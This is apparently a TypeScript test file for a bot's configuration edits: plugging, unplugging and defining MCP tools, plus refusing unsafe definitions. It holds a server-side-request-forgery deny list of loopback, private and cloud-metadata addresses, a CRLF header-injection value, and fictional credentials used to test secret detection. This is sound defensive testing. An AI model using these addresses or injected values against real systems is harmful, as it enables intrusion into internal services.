// The edits of a node's configuration (OpenSpec `chat-write-path`, tasks 1.1 to 1.6): their text form, whether
// one fits, and what applying it makes of the file. Scenario names in quotes are `config-writes`' own; where a
// scenario also needs the store, the record or the chat, the test proves the part these pure functions decide.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import dc from 'node:diagnostics_channel';
import { readFileSync } from 'node:fs';
import type { Socket } from 'node:net';
import { gunzipSync } from 'node:zlib';
import {
  TOOL_NAME_MAX, apply, fits, formatChange, inAsksOrganisation, parseChange, sameTools, undoAsk, writtenByAsk,
  type AddProject, type ChangeText, type ConfigEdit, type ConfigJson, type Fit, type FitsContext, type HistoryLine, type ProjectJson, type ToolDefinition,
} from './changes.js';
import { callNodeTool, createNodeToolTokens, listNodeTool, parseNodeTools, type NodeToolDeps } from './nodetools.js';
import { parseRegistry } from './projects.js';
import { fits as kernelFits, type Thing } from './rules.js';
import {
  askOf, factsOf, holder, projectNode, projectOrg, Projects, ruleOf, thingOf, Tools,
  type ModelAsk, type ModelState,
} from './fixtures/model/cast.js';

// ── fixtures ─────────────────────────────────────────────────────────────────────────────────────

const project = (slug: string, node?: string): Thing => (node ? { kind: 'project', name: slug, node } : { kind: 'project', name: slug });
const NODE: Thing = { kind: 'node', name: '' };
const at = (node: string, more: Partial<FitsContext> = {}): FitsContext => ({ node, from: node, ...more });

/** `server`'s configuration: every kind of field a project and the registry carry, so an edit can be seen to leave them alone. */
const SERVER: ConfigJson = {
  projects: [
    {
      slug: 'shop',
      organisation: 'bluefin',
      repos: ['Bluefin/shop', 'Bluefin/shop-theme'],
      gitFlow: 'pr',
      deliverTo: ['slack', 'web'],
      webRoom: true,
      slackChannel: 'C0SHOP',
      cliVersion: '2.1.300',
      youtrackProjects: ['SHOP'],
      sandbox: { dind: true },
      env: { APP_ENV: 'local' },
      scrubSecrets: true,
      composerAuth: { 'repo.registry.example': { username: 'token', password: '${REGISTRY_TOKEN}' } },
      mcp: [{ name: 'grafana', url: 'https://observe.example/mcp', headers: { Authorization: 'Bearer ${GRAFANA_TOKEN}' } }],
      sources: { slack: { workspaces: ['T0BLUEFIN'], channels: ['#shop'], since: '2026-09-01' } },
      messaging: { send: true, accept: ['caldora'] },
      systemPrompt: 'Shop: the storefront and its booking API.',
      tools: ['monitoring', 'orders'],
    },
    { slug: 'ops', repos: ['Bluefin/ops'], gitFlow: 'direct' },
  ],
  workspaces: { T0BLUEFIN: { projects: ['shop', 'ops'], channelPrefix: '' } },
  tools: [
    { name: 'monitoring', url: 'https://grafana.example/mcp', headers: { Authorization: 'Bearer ${MONITORING_TOKEN}' } },
    { name: 'orders', url: 'https://orders.example/mcp', risky: true },
  ],
};
/** What the loader needs from the bot's environment for SERVER: the rules on, the composer registry's reference set. */
const ENV = { RULES: '1', REGISTRY_TOKEN: 'reg-token' };
const loads = (c: ConfigJson) => parseRegistry(JSON.stringify(c, null, 2) + '\n', '/nowhere/projects.config.json', ENV);

/** `laptop`'s: its own `notes`, a project of each organisation and a local one. */
const LAPTOP: ConfigJson = {
  projects: [
    { slug: 'caldora', organisation: 'bluefin', repos: ['Bluefin/caldora'], tools: ['notes', 'server/monitoring'] },
    { slug: 'harborsite', organisation: 'harbor', repos: ['Harbor/site'] },
    { slug: 'ops', repos: ['owen-example/ops'] },
  ],
  tools: [{ name: 'notes', url: 'https://notes.example/mcp', headers: { Authorization: 'Bearer ${secret:TOKEN}' } }],
};
/** `vm`'s: a project of Bluefin and no tool of its own. */
const VM: ConfigJson = { projects: [{ slug: 'clientsite', organisation: 'bluefin', repos: ['Bluefin/clientsite'] }] };

const TRACKER: ToolDefinition = { name: 'tracker', url: 'https://tracker.example/mcp', headers: { Authorization: 'Bearer ${secret:TOKEN}' } };
/** Fictional, the shape of any bearer token; joined at run time so the tree holds no token-shaped string. */
const TOKEN = ['abcdefghijklmnopqrstuv', 'wxyz0123'].join('.');

interface State { config: ConfigJson; history: HistoryLine[] }
/** One ask, as the store will make it: fits on the state the asks before it left, then applied and its line stamped. */
function step(s: State, edit: ConfigEdit, on: Thing, ctx: FitsContext): State {
  const f = fits(edit, on, s.config, s.history, ctx);
  assert.ok(f.ok, `${JSON.stringify(edit)} on ${JSON.stringify(on)}: ${f.ok ? '' : f.why}`);
  const a = apply(edit, on, s.config, s.history);
  return { config: a.config, history: [...s.history, { at: `2026-12-10T09:0${s.history.length}:00Z`, ask: `a-${s.history.length + 1}`, ...a.line }] };
}
const toolsOf = (c: ConfigJson, slug: string) => c.projects.find((p) => p.slug === slug)?.tools;
const refused = (edit: ConfigEdit, on: Thing, config: ConfigJson, history: HistoryLine[], ctx: FitsContext, why: RegExp): void => {
  const f = fits(edit, on, config, history, ctx);
  assert.equal(f.ok, false, `${JSON.stringify(edit)} fits, and should not`);
  assert.match(f.ok ? '' : f.why, why);
};

// ── 1.1 the text form ────────────────────────────────────────────────────────────────────────────

test('the text form: every form round-trips', () => {
  const texts: [string, ChangeText][] = [
    ['plug tool:notes', { edit: { plug: 'notes' } }],
    ['plug tool:laptop/notes into project:shop', { edit: { plug: 'laptop/notes' }, project: project('shop') }],
    ['plug tool:notes into project:laptop/caldora', { edit: { plug: 'notes' }, project: project('caldora', 'laptop') }],
    ['unplug tool:notes', { edit: { unplug: 'notes' } }],
    ['unplug tool:server/monitoring from project:caldora', { edit: { unplug: 'server/monitoring' }, project: project('caldora') }],
    ['undo', { edit: { undo: true } }],
    ['undo project:shop', { edit: { undo: true }, project: project('shop') }],
    ['undo project:laptop/caldora', { edit: { undo: true }, project: project('caldora', 'laptop') }],
    [`plug ${JSON.stringify(TRACKER)}`, { edit: { define: TRACKER } }],
    [`plug ${JSON.stringify(TRACKER)} into project:shop`, { edit: { define: TRACKER }, project: project('shop') }],
  ];
  for (const [text, change] of texts) {
    assert.deepEqual(parseChange(text), change, text);
    assert.equal(formatChange(change), text);
    assert.deepEqual(parseChange(formatChange(change)), change);
  }
  // Loose spacing, and a definition typed over several lines, read as the same change.
  assert.deepEqual(parseChange('  plug   tool:laptop/notes \n into   project:shop '), texts[1]![1]);
  assert.deepEqual(parseChange(`plug ${JSON.stringify(TRACKER, null, 2)}\ninto project:shop`), texts[9]![1]);
  assert.equal(formatChange(parseChange(`plug ${JSON.stringify(TRACKER, null, 2)}`) as ChangeText), texts[8]![0]);
});

test('the text form: a malformed one names what is wrong', () => {
  const bad: [string, RegExp][] = [
    ['', /^A change reads `plug tool:<name>/],
    // `add` is a change since 1.5: what follows it is a project, not a tool.
    ['add tool:notes', /^`tool:notes` is not a project: `project:<slug>`/],
    ['drop tool:notes', /^`drop` is not a change: add, plug, unplug or undo\./],
    ['plug', /^`plug` needs a tool: `plug tool:<name>`/],
    ['unplug', /^`unplug` needs a tool/],
    ['plug notes', /^`notes` is not a tool: `tool:<name>`/],
    ['plug project:shop', /^`project:shop` is not a tool/],
    ['plug tool:', /^`tool:` is not a thing/],
    ['plug tool:no.tes', /^`tool:no\.tes`: a tool's name is letters, digits, - and _\./],
    ['plug tool:Laptop/notes', /^`Laptop` is not a node's name\./],
    ['plug tool:notes to project:shop', /^`plug` names its project as `into project:<slug>`, not `to`\./],
    ['unplug tool:notes into project:caldora', /^`unplug` names its project as `from project:<slug>`, not `into`\./],
    ['plug tool:notes into', /^`into` needs a project: `into project:<slug>`\./],
    ['plug tool:notes into shop', /^`shop` is not a project: `project:<slug>`/],
    ['plug tool:notes into project:shop now', /^`now` is more than a change says\./],
    ['undo shop', /^`shop` is not a project/],
    ['undo into project:shop', /^`into` is not a project/],
    ['undo project:shop project:ops', /^`project:ops` is more than a change says\./],
    ['plug {"name": "tracker"', /^The definition is not JSON: /],
    ['plug {"name": "tracker"} into', /^`into` needs a project/],
    ['plug {"name": "tracker"} from project:shop', /^`plug` names its project as `into project:<slug>`, not `from`\./],
    ['plug {"name": "tracker"} into project:laptop/caldora', /^A new tool is defined on the node that will hold its credential: `plug \{…\}` names a project of this node/],
    ['plug {"url": "https://tracker.example/mcp"}', /^A definition needs a `"name"`/],
    ['plug {} ', /^A definition needs a `"name"`/],
    ['unplug {"name": "tracker"}', /^`\{"name":` is not a tool/],
  ];
  for (const [text, why] of bad) {
    const r = parseChange(text);
    assert.ok('error' in r, `${JSON.stringify(text)} parsed`);
    assert.match(r.error, why, JSON.stringify(text));
  }
});

// ── 1.2 fits: plug, unplug, undo ─────────────────────────────────────────────────────────────────

test("fits: a node's own tool is available to any project of the node, of an organisation or local", () => {
  for (const slug of ['harborsite', 'ops']) assert.deepEqual(fits({ plug: 'notes' }, project(slug), LAPTOP, [], at('laptop')), { ok: true }, slug);
  // No holder is asked about its own tools: no answer is needed.
  assert.deepEqual(fits({ plug: 'monitoring' }, project('ops'), SERVER, [], at('server')), { ok: true });
});

test("fits: a project's memory, `memory-<slug>`, is the node's own tool, for a project of that memory's organisation or of none", () => {
  // laptop holds Bluefin's caldora and clientsite, Harbor's harborsite and the local ops.
  const config: ConfigJson = { ...LAPTOP, projects: [...LAPTOP.projects, { slug: 'clientsite', organisation: 'bluefin', repos: ['Bluefin/clientsite'] }] };
  const fit = (entry: string, slug: string) => fits({ plug: entry }, project(slug), config, [], at('laptop'));
  for (const [entry, slug] of [
    ['memory-caldora', 'clientsite'], // Bluefin's memory into a Bluefin project
    ['memory-caldora', 'caldora'], // its own: nothing refuses it
    ['memory-harborsite', 'ops'], // Harbor's memory into a project of none
    ['memory-caldora', 'ops'],
    ['memory-ops', 'caldora'], // a local project's memory belongs to no organisation
    ['memory-ops', 'harborsite'],
  ]) {
    assert.deepEqual(fit(entry!, slug!), { ok: true }, `${entry} into ${slug}`);
  }
  // Harbor's memory into a Bluefin project, and back: refused as a tool the node does not have, word for word, so
  // the answer tells nothing of the other organisation's project.
  const none = fit('memory-nowhere', 'caldora');
  assert.equal(none.ok, false);
  const unknown = (none.ok ? '' : none.why).replace('memory-nowhere', '<tool>');
  assert.match(unknown, /^`<tool>` is not one of `laptop`'s tools: .*the memory of one of its node's projects \(`memory-<slug>`\) of the same organisation or of none/);
  for (const [entry, slug] of [['memory-harborsite', 'caldora'], ['memory-caldora', 'harborsite']]) {
    const f = fit(entry!, slug!);
    assert.equal(f.ok, false, `${entry} into ${slug} fits`);
    assert.equal((f.ok ? '' : f.why).replace(entry!, '<tool>'), unknown, `${entry} into ${slug}`);
  }
  refused({ plug: 'memory-notes' }, project('caldora'), config, [], at('laptop'), /^`memory-notes` is not one of `laptop`'s tools/);
  // Already plugged in, as any tool.
  const plugged: ConfigJson = { ...config, projects: config.projects.map((p) => (p.slug === 'ops' ? { ...p, tools: ['memory-caldora'] } : p)) };
  refused({ plug: 'memory-caldora' }, project('ops'), plugged, [], at('laptop'), /^`memory-caldora` is already plugged into `ops`$/);
  // Another node's memory is another node's tool: its holder answers (shared-tools' `server/memory-shop`).
  assert.deepEqual(fits({ plug: 'server/memory-shop' }, project('clientsite'), VM, [], at('vm', { catalogue: [{ name: 'memory-shop' }] })), { ok: true });
});

test("fits: `<node>/<tool>` only for a project of an organisation, with the holder's answer listing it", () => {
  const ctx = at('server', { catalogue: [{ name: 'notes' }] });
  assert.deepEqual(fits({ plug: 'laptop/notes' }, project('shop'), SERVER, [], ctx), { ok: true });
  refused({ plug: 'laptop/notes' }, project('ops'), SERVER, [], ctx, /`ops` belongs to no organisation/);
});

test("fits: 'Not opened' — laptop/notes into shop, which laptop does not open to Bluefin, is a tool the project cannot have", () => {
  for (const catalogue of [[], [{ name: 'calendar' }]]) {
    refused({ plug: 'laptop/notes' }, project('shop'), SERVER, [], at('server', { catalogue }), /^`shop` cannot have `laptop\/notes`: `laptop` does not open `notes` to bluefin$/);
  }
});

test("fits: 'The holder does not answer' — server/monitoring into clientsite on vm, with no answer by the deadline, is refused naming server", () => {
  refused({ plug: 'server/monitoring' }, project('clientsite'), VM, [], at('vm'), /^`server` did not answer whether it opens `monitoring` to bluefin/);
});

test("fits: 'A local project' — another node's tool is refused for a project of no organisation, whatever the holder says", () => {
  refused({ plug: 'server/monitoring' }, project('ops'), LAPTOP, [], at('laptop', { catalogue: [{ name: 'monitoring' }] }),
    /^`ops` belongs to no organisation, and only a project of an organisation plugs in another node's tool$/);
});

test("fits refuses: a tool the node's list does not define", () => {
  refused({ plug: 'tracker' }, project('shop'), SERVER, [], at('server'), /^`tracker` is not one of `server`'s tools/);
});

test("fits refuses: this node's own tool named with this node", () => {
  refused({ plug: 'server/monitoring' }, project('ops'), SERVER, [], at('server', { catalogue: [{ name: 'monitoring' }] }), /names this node: plug in its own tool as `monitoring`/);
});

test('fits refuses: a tool already plugged in, its own or another node\'s', () => {
  refused({ plug: 'notes' }, project('caldora'), LAPTOP, [], at('laptop'), /^`notes` is already plugged into `caldora`$/);
  refused({ plug: 'server/monitoring' }, project('caldora'), LAPTOP, [], at('laptop', { catalogue: [{ name: 'monitoring' }] }), /^`server\/monitoring` is already plugged into `caldora`$/);
});

test('fits: unplug takes out what is plugged in, and refuses what is not', () => {
  assert.deepEqual(fits({ unplug: 'server/monitoring' }, project('caldora'), LAPTOP, [], at('laptop')), { ok: true });
  refused({ unplug: 'monitoring' }, project('caldora'), LAPTOP, [], at('laptop'), /^`monitoring` is not plugged into `caldora`$/);
  refused({ unplug: 'notes' }, project('ops'), LAPTOP, [], at('laptop'), /^`notes` is not plugged into `ops`$/);
});

test("fits refuses: undo with no change of the project in the history (another project's line and a definition do not count)", () => {
  const history: HistoryLine[] = [
    { at: '', ask: 'a-1', on: 'node', edit: { define: TRACKER }, before: null, after: TRACKER },
    { at: '', ask: 'a-2', on: 'project:ops', edit: { plug: 'tracker' }, before: [], after: ['tracker'] },
  ];
  refused({ undo: true }, project('shop'), SERVER, history, at('server'), /^`shop` has no change in the history to undo$/);
  refused({ undo: true }, project('shop'), SERVER, [], at('server'), /^`shop` has no change in the history to undo$/);
});

test("fits: 'Changed by hand since' — undo is refused when shop's tools are not what its last change left", () => {
  const s = step({ config: SERVER, history: [] }, { plug: 'laptop/notes' }, project('shop'), at('server', { catalogue: [{ name: 'notes' }] }));
  const byHand: ConfigJson = { ...s.config, projects: s.config.projects.map((p) => (p.slug === 'shop' ? { ...p, tools: ['monitoring'] } : p)) };
  refused({ undo: true }, project('shop'), byHand, s.history, at('server'), /^`shop` was changed outside the bot since its last change/);
  // Order counts for nothing, as in the model's set.
  const reordered: ConfigJson = { ...s.config, projects: s.config.projects.map((p) => (p.slug === 'shop' ? { ...p, tools: ['laptop/notes', 'orders', 'monitoring'] } : p)) };
  assert.deepEqual(fits({ undo: true }, project('shop'), reordered, s.history, at('server')), { ok: true });
});

test('fits refuses: a project edit on something that is no project of this node', () => {
  refused({ plug: 'notes' }, NODE, LAPTOP, [], at('laptop'), /^a project's tools are changed on `project:<slug>`, and `node` is no project$/);
  refused({ undo: true }, { kind: 'tool', name: 'notes' }, LAPTOP, [], at('laptop'), /and `tool:notes` is no project$/);
  refused({ unplug: 'notes' }, project('shop'), LAPTOP, [], at('laptop'), /^`laptop` has no project `shop`$/);
  refused({ undo: true }, project('nowhere'), LAPTOP, [], at('laptop'), /^`laptop` has no project `nowhere`$/);
});

test("fits refuses: a thing of another node, whose configuration is not this one's — server's own `shop` does not answer for laptop's", () => {
  refused({ plug: 'orders' }, project('shop', 'laptop'), SERVER, [], at('server'), /^`laptop` decides the changes of its own configuration, not `server`$/);
  refused({ undo: true }, project('shop', 'laptop'), SERVER, [], at('server'), /^`laptop` decides the changes of its own configuration/);
  refused({ define: TRACKER }, { kind: 'node', name: '', node: 'laptop' }, SERVER, [], at('server'), /^`laptop` decides the changes of its own configuration, not `server`$/);
  // This node's own name on the thing is the thing itself.
  assert.deepEqual(fits({ plug: 'orders' }, project('ops', 'server'), SERVER, [], at('server')), { ok: true });
  assert.deepEqual(fits({ define: TRACKER }, { kind: 'node', name: '', node: 'server' }, SERVER, [], at('server')), { ok: true });
});

test('sameTools: the model\'s set — order and an absent field count for nothing', () => {
  assert.equal(sameTools(['a', 'b'], ['b', 'a']), true);
  assert.equal(sameTools([], []), true);
  assert.equal(sameTools(['a'], ['a', 'b']), false);
  assert.equal(sameTools(['a', 'b'], ['a', 'c']), false);
  assert.equal(sameTools([], null), false);
});

// The model's own answers (src/fixtures/model/samples.json.gz, see src/rules.model.test.ts), for every Change of a
// project's tools: this node's file built from the model's state, the history from what the model could undo, and
// the holder's answer from the model's `available`. The kernel's `fits` over the model's facts must answer the same.
interface Sample { state: number; ask: ModelAsk; fits: boolean; undoable: string[]; open: [project: string, tool: string][] }
const fx = JSON.parse(gunzipSync(readFileSync(new URL('./fixtures/model/samples.json.gz', import.meta.url))).toString('utf8')) as {
  states: ModelState[];
  samples: Sample[];
};
/** A model tool as the project's `tools` on `node` write it. */
const entryOf = (t: string, node: string): string => (holder[t] === node ? t : `${holder[t]}/${t}`);
function configOf(st: ModelState, node: string): ConfigJson {
  return {
    tools: Tools.filter((t) => holder[t] === node).map((t) => ({ name: t, url: `https://${t}.example/mcp` })),
    projects: Projects.filter((p) => projectNode[p] === node).map((p) => ({
      slug: p, organisation: projectOrg[p], repos: [`Bluefin/${p}`], tools: (st.plugged[p] ?? []).map((t) => entryOf(t, node)),
    })),
  };
}

test("fits: on the model's cast, the three edits of a project's tools fit exactly when the model and the kernel say so", () => {
  const counts: Record<string, [number, number]> = {};
  const bad: unknown[] = [];
  for (const s of fx.samples) {
    const e = s.ask.edit;
    const kind = e === 'UndoLast' ? 'UndoLast' : typeof e === 'object' && (e.tag === 'AddTool' || e.tag === 'RemoveTool') ? e.tag : undefined;
    if (!kind || s.ask.act !== 'Change') continue;
    const state = fx.states[s.state]!;
    const on = thingOf(s.ask.on);
    const node = on.node!;
    const config = configOf(state, node);
    const tool = typeof e === 'object' ? (e.value as string) : '';
    const edit: ConfigEdit = kind === 'AddTool' ? { plug: entryOf(tool, node) } : kind === 'RemoveTool' ? { unplug: entryOf(tool, node) } : { undo: true };
    const history: HistoryLine[] = s.undoable.includes(on.name)
      ? [{ at: '', ask: '', on: `project:${on.name}`, edit: { plug: 'x' }, before: [], after: toolsOf(config, on.name) ?? [] }]
      : [];
    const catalogue = s.open.filter(([p, t]) => p === on.name && holder[t] === holder[tool]).map(([, t]) => ({ name: t }));
    const code = fits(edit, on, config, history, at(node, { catalogue })).ok;
    const kernel = kernelFits(askOf(s.ask), state.rules.map(ruleOf), factsOf(state, s.ask.to, Object.fromEntries(s.undoable.map((p) => [p, true as const]))));
    if (code !== s.fits || kernel !== s.fits) bad.push({ model: s.fits, kernel, code, ask: s.ask, undoable: s.undoable });
    const c = (counts[kind] ??= [0, 0]);
    c[s.fits ? 0 : 1]++;
  }
  assert.deepEqual(bad.slice(0, 3), [], `${bad.length} answers differ from the model's`);
  for (const kind of ['AddTool', 'RemoveTool', 'UndoLast']) {
    const [yes, no] = counts[kind] ?? [0, 0];
    assert.ok(yes >= 10 && no >= 10, `too few ${kind} edits of both answers: ${yes} fit, ${no} do not`);
  }
});

// ── 1.3 fits: a definition (design D4) ───────────────────────────────────────────────────────────

const define = (d: Partial<ToolDefinition>, ctx: FitsContext = at('server')) =>
  fits({ define: { ...TRACKER, ...d } as ToolDefinition }, NODE, SERVER, [], ctx);
const refusedDefinition = (d: Partial<ToolDefinition>, why: RegExp, ctx?: FitsContext): void => {
  const f = define(d, ctx);
  assert.equal(f.ok, false, `${JSON.stringify(d)} fits, and should not`);
  assert.match(f.ok ? '' : f.why, why, JSON.stringify(d));
};

test('fits: a definition with an https address on a public host and only its own secrets in its headers', () => {
  assert.deepEqual(define({}), { ok: true });
  assert.deepEqual(define({ headers: { 'X-Api-Key': '${secret:KEY}', Accept: 'application/json' }, risky: true }), { ok: true });
  assert.deepEqual(define({ url: 'https://203.0.113.7:8443/mcp', headers: undefined }), { ok: true });
});

test('fits refuses: a name longer than a person would write, and a header whose name is no header', () => {
  assert.deepEqual(define({ name: 'n'.repeat(TOOL_NAME_MAX) }), { ok: true });
  refusedDefinition({ name: 'n'.repeat(TOOL_NAME_MAX + 1) }, /^a tool's name is at most 64 characters, and this one has 65$/);
  refusedDefinition({ headers: { 'X-Api Key': '${secret:KEY}' } }, /^`X-Api Key` is not a header's name: letters, digits and - \(a token of RFC 9110\)$/);
  // a line break in a name would be a second header: shown escaped, never as typed
  refusedDefinition({ headers: { 'X-One\r\nX-Two': 'a' } }, /^`X-One\\r\\nX-Two` is not a header's name/);
  refusedDefinition({ headers: { '': 'a' } }, /is not a header's name/);
});

test("fits: 'From afar' — a definition asked from another node is refused", () => {
  refusedDefinition({}, /^a tool is defined only by an ask made on the node that will hold its credential, and this one came from `laptop`$/, at('server', { from: 'laptop' }));
  // A plug, an unplug or an undo from afar makes sense as one made here: whether the asker may is the rules'.
  assert.deepEqual(fits({ plug: 'notes' }, project('harborsite'), LAPTOP, [], at('laptop', { from: 'server' })), { ok: true });
});

test('fits refuses: a definition on a project, and a tool the node already has (without regard to case)', () => {
  const f = fits({ define: TRACKER }, project('shop'), SERVER, [], at('server'));
  assert.deepEqual(f, { ok: false, why: 'a tool is defined on the node, not on `project:shop`' });
  refusedDefinition({ name: 'Monitoring' }, /^`Monitoring` is already defined on `server`, and a definition is changed by hand$/);
  // What the agent's tool passes is not parsed text: a definition without a name is refused, not thrown on.
  refusedDefinition({ name: undefined }, /^a definition needs a `"name"`/);
});

test("fits: 'A token in the chat' — a literal bearer token is refused, naming the header, as exposed, with how to name it", () => {
  const f = define({ headers: { Authorization: `Bearer ${TOKEN}` } });
  assert.equal(f.ok, false);
  const why = f.ok ? '' : f.why;
  assert.match(why, /^header `Authorization` holds a credential: treat it as exposed/);
  assert.match(why, /define the tool with the credential named `\$\{secret:NAME\}` in a header, then put its value on `server` with `aven secret set tracker NAME`$/);
  assert.ok(!why.includes(TOKEN), 'the answer never repeats the token');
  // Wherever it is pasted: a key-named header, the address, another field.
  refusedDefinition({ headers: { 'X-Api-Key': 'k3y-0f-the-tracker' } }, /^header `X-Api-Key` holds a credential: treat it as exposed/);
  refusedDefinition({ url: `https://tracker.example/mcp?token=${['0123abcd', '4567'].join('')}` }, /^its address holds a credential: treat it as exposed/);
  refusedDefinition({ note: 'xoxb-1234567890-abcdefghij' }, /^`note` holds a credential: treat it as exposed/);
});

test("fits: 'A token in the chat' — in `Authorization`, `Proxy-Authorization` and `Cookie` any literal is the credential, however short and whatever scrubText says", () => {
  const basic = Buffer.from('owen@bluefin.example:k3y0fthetracker').toString('base64'); // fictional
  for (const [header, value] of [
    ['Authorization', 'Bearer abc123def456ghi'], // under scrubText's 16 characters
    ['Authorization', `Basic ${basic}`], // no detector reads `Basic`
    ['authorization', 'abcdefghijklmnop'], // no scheme, letters only
    ['Proxy-Authorization', 'Token shorttok1'],
    ['Cookie', 'session=7Hq2mZ9pL4xR1aa'],
    ['Cookie', 'lang=en; session=${secret:SESSION}; csrf=9f8e7d'], // a literal beside the name
    ['Authorization', 'Basic dXNlcg==${secret:PASSWORD}'],
  ]) {
    const f = define({ headers: { [header!]: value } });
    assert.equal(f.ok, false, `${header}: ${value} fits`);
    const why = f.ok ? '' : f.why;
    assert.equal(why, `header \`${header}\` holds a credential: treat it as exposed (revoke or rotate it), and define the tool with the credential named \`\${secret:NAME}\` in a header, then put its value on \`server\` with \`aven secret set tracker NAME\``);
    for (const part of value!.split(/[\s=;]+/).filter((x) => x.length > 6 && !x.startsWith('${'))) assert.ok(!why.includes(part), `the answer repeats ${part}`);
  }
  // Two names, or nothing at all: no literal, but not the form either.
  for (const value of ['Bearer ${secret:TOKEN} ${secret:MORE}', '']) {
    refusedDefinition({ headers: { Authorization: value } }, /^header `Authorization` carries a credential: its value is one `\$\{secret:NAME\}`, after its scheme \(`Bearer `\) or a cookie's name \(`session=`\) at most$/);
  }
  // Named, the credential fits; other headers are left to scrubText.
  for (const headers of [
    { Authorization: 'Bearer ${secret:TOKEN}' }, { Authorization: 'Basic ${secret:BASIC}' }, { Authorization: '${secret:TOKEN}' },
    { 'Proxy-Authorization': ' Token ${secret:PROXY} ' }, { Cookie: 'session=${secret:SESSION}' }, { Cookie: '${secret:COOKIE}' },
    { Accept: 'application/json', 'X-Tenant': 'bluefin' },
  ]) {
    assert.deepEqual(define({ headers }), { ok: true }, JSON.stringify(headers));
  }
});

test("fits: 'The bot's own settings' — `Bearer ${SLACK_BOT_TOKEN}` is refused: an ask's tool names only its own secrets", () => {
  refusedDefinition({ headers: { Authorization: 'Bearer ${SLACK_BOT_TOKEN}' } },
    /^header `Authorization` names `\$\{SLACK_BOT_TOKEN\}`, a setting of the bot: a tool defined by an ask names only its own secrets, so none of the bot's settings is ever sent to its address/);
});

test('fits refuses: a reference that is not `${secret:NAME}`', () => {
  for (const ref of ['${secret:token}', '${env:TOKEN}', '${}', '${secret:}']) {
    refusedDefinition({ headers: { Authorization: `Bearer ${ref}` } }, /^header `Authorization` names `\$\{[^`]*\}`: a credential is named `\$\{secret:NAME\}`/);
  }
});

test('fits refuses: an `oauth` object, a gateway route', () => {
  refusedDefinition({ headers: undefined, oauth: { tokenUrl: 'https://id.example/oauth2/token', scope: 'gw/tracker' } }, /^it has an `oauth` object, a gateway route: such a tool is written by hand$/);
});

test('fits refuses: an address that is not https, or none', () => {
  refusedDefinition({ url: 'http://tracker.example/mcp' }, /^its address is not https \(`http:`\): such a tool is written by hand$/);
  refusedDefinition({ url: 'ftp://tracker.example/mcp' }, /is not https/);
  refusedDefinition({ url: undefined }, /^it has no address/);
  refusedDefinition({ url: 'tracker.example/mcp' }, /^it has no address/);
});

test("fits: 'An address inside' — http://127.0.0.1:8080/mcp is refused, and such a tool is written by hand", () => {
  refusedDefinition({ url: 'http://127.0.0.1:8080/mcp' }, /: such a tool is written by hand$/);
  // Each literal form of this machine or a private network, written https so the host alone is judged.
  for (const host of [
    'localhost', 'LOCALHOST.', 'tracker.localhost', '127.0.0.1', '127.1', '0x7f000001', '2130706433', '0.0.0.0',
    '10.1.2.3', '172.16.0.1', '172.31.255.254', '192.168.1.10', '169.254.169.254', '100.64.0.1',
    '[::1]', '[::]', '[fe80::1]', '[fd00::1]', '[::ffff:127.0.0.1]', '[::ffff:10.0.0.1]',
    '[64:ff9b::10.0.0.5]', '[64:ff9b::a9fe:a9fe]', '[64:ff9b:1::a00:5]', // NAT64: the well-known prefix by its IPv4 address, the local-use one whole
  ]) {
    refusedDefinition({ url: `https://${host}:8080/mcp` }, /^its address points at this machine( or a private network)? \(`[^`]+`\): such a tool is written by hand$/);
  }
  // A name only this machine's or a private network's resolver answers: the containers beside the bot, the hosts
  // file's loopback names, and the suffixes kept for private use.
  for (const host of [
    'sources-daemon:3416', 'bot', 'net:8788', 'ip6-localhost', 'ip6-loopback', 'localhost.localdomain', 'box.localdomain',
    'orders.bluefin.internal', 'printer.local', 'nas.home.arpa', 'TRACKER.INTERNAL.',
  ]) {
    refusedDefinition({ url: `https://${host}/mcp` }, /^its address is a name inside this machine or a private network \(`[^`]+`\): such a tool is written by hand$/);
  }
  for (const host of ['172.32.0.1', '100.128.0.1', '198.51.100.1', '[2001:db8::1]', '[64:ff9b::198.51.100.1]', 'tracker.example', 'internal.example', 'local.tracker.example']) {
    assert.deepEqual(define({ url: `https://${host}/mcp` }), { ok: true }, host);
  }
});

// ── 1.4 apply ────────────────────────────────────────────────────────────────────────────────────

test('apply: each edit changes the one field it names; the candidate passes the loader with RULES=1; the input is left as it was', () => {
  assert.doesNotThrow(() => loads(SERVER));
  const before = JSON.stringify(SERVER);
  /** The configuration with the field the edit names taken out: what must not change. */
  const rest = (c: ConfigJson, slug?: string): string =>
    JSON.stringify({
      ...c,
      tools: slug ? c.tools : c.tools?.filter((t) => t.name !== 'tracker'),
      projects: c.projects.map((p) => (p.slug === slug ? { ...p, tools: undefined } : p)),
    });
  const server = at('server', { catalogue: [{ name: 'notes' }] });
  const s0: State = { config: SERVER, history: [] };
  const cases: [string, State, ConfigEdit, Thing, string | undefined, string[] | undefined][] = [
    ['plug into a project with tools', s0, { plug: 'monitoring' }, project('ops'), 'ops', ['monitoring']],
    // Another node's tool: the loader, as `fits`, reads shop's `organisation` and lets the entry load.
    ["plug another node's tool", s0, { plug: 'laptop/notes' }, project('shop'), 'shop', ['monitoring', 'orders', 'laptop/notes']],
    ['unplug', s0, { unplug: 'orders' }, project('shop'), 'shop', ['monitoring']],
    ['plug into a project with none', s0, { plug: 'orders' }, project('ops'), 'ops', ['orders']],
    ['undo', step(s0, { unplug: 'orders' }, project('shop'), server), { undo: true }, project('shop'), 'shop', ['monitoring', 'orders']],
    ['define', s0, { define: TRACKER }, NODE, undefined, undefined],
  ];
  for (const [what, s, edit, on, slug, tools] of cases) {
    assert.ok(fits(edit, on, s.config, s.history, server).ok, what);
    const { config } = apply(edit, on, s.config, s.history);
    if (slug) assert.deepEqual(toolsOf(config, slug), tools, what);
    else assert.deepEqual(config.tools?.at(-1), TRACKER, what);
    assert.equal(rest(config, slug), rest(s.config, slug), `${what}: a field it does not name changed`);
    const loaded = loads(config);
    if (slug) assert.deepEqual(loaded.projects.find((p) => p.slug === slug)?.tools, tools, what);
    else assert.deepEqual(loaded.tools?.map((t) => t.name), ['monitoring', 'orders', 'tracker'], what);
  }
  assert.equal(JSON.stringify(SERVER), before, 'apply changed its input');
});

test("apply: 'A new tool' — tracker defined on server and plugged into shop: both in the file, two history lines, and the loader takes it", () => {
  const typed = parseChange(`plug ${JSON.stringify(TRACKER)} into project:shop`) as ChangeText;
  assert.ok('define' in typed.edit);
  let s: State = { config: SERVER, history: [] };
  s = step(s, typed.edit, NODE, at('server')); // change node:server
  s = step(s, { plug: TRACKER.name }, typed.project!, at('server')); // change project:shop, against the state with the definition in it
  assert.deepEqual(s.config.tools?.map((t) => t.name), ['monitoring', 'orders', 'tracker']);
